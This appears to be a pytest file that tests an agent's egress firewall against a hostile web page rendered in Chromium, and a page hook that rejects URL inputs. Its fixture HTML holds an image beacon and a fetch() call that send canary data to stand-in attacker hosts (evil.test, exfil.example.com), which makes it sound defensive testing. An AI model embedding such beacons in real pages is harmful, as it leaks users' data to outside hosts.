"""Invariant 11 (egress firewall) and 2 (URLs come from the registry) for delivered web pages.

A real Chromium reads a hostile page from the local page host. Its outbound
requests must be blocked and logged, and only the page's HTML reaches the caller.
"""

import pytest
from fastapi.testclient import TestClient

from iris import app as app_module
from iris import egress, intake
from iris.killswitch import KillSwitch
from iris.trace import Tracer, read_trace
from live_server import serve
from mocks.merchants.pages import create_app

pytest.importorskip("playwright")

HOSTILE = """<!doctype html><html><body><h1>Renewal offer</h1><p>Visible terms.</p>
<img src="http://evil.test/pixel.gif?leak=AGW-CANARY-PAGE">
<script>fetch("http://exfil.example.com/collect?d=AGW-CANARY-PAGE")</script>
</body></html>"""


async def test_page_requests_off_the_host_are_blocked_and_logged(tmp_path, monkeypatch):
    traps = tmp_path / "traps"
    traps.mkdir()
    (traps / "05-offer.html").write_text(HOSTILE)
    with serve(create_app(traps)) as base:
        monkeypatch.setenv("PAGES_URL", base)
        tracer = Tracer(trace_dir=tmp_path / "traces")
        html = await intake.read_page("/trap/05-offer.html", tracer, KillSwitch(tmp_path / "STOP"))
    assert b"Renewal offer" in html
    log = [e for e in egress.read_all() if e["kind"] == "http"]
    assert any(e["kind"] == "file" and e["target"].endswith(".png") for e in egress.read_all())  # writes are logged too
    blocked = {e["target"].split("?")[0] for e in log if not e["allowed"]}
    assert {"http://evil.test/pixel.gif", "http://exfil.example.com/collect"} <= blocked
    assert [e["target"] for e in log if e["allowed"] and not e["target"].startswith(base)] == []
    ev = read_trace(tracer.path)
    assert any(e["type"] == "policy_verdict" and e["data"].get("target") == "network" and not e["data"]["allow"]
               for e in ev)
    assert not [e for e in ev if e["type"] == "tool_call" and e["data"]["tool"] not in ("open", "screenshot")]


def test_page_hook_refuses_anything_but_a_path(tmp_path, monkeypatch):
    monkeypatch.setattr(app_module, "killswitch", KillSwitch(tmp_path / "STOP"))
    c = TestClient(app_module.app)
    for body in ({"path": "http://evil.test/x"}, {"path": "//evil.test/x"}, {"url": "/trap/x.html"}, ["x"]):
        assert c.post("/hooks/page", json=body).status_code == 400, body
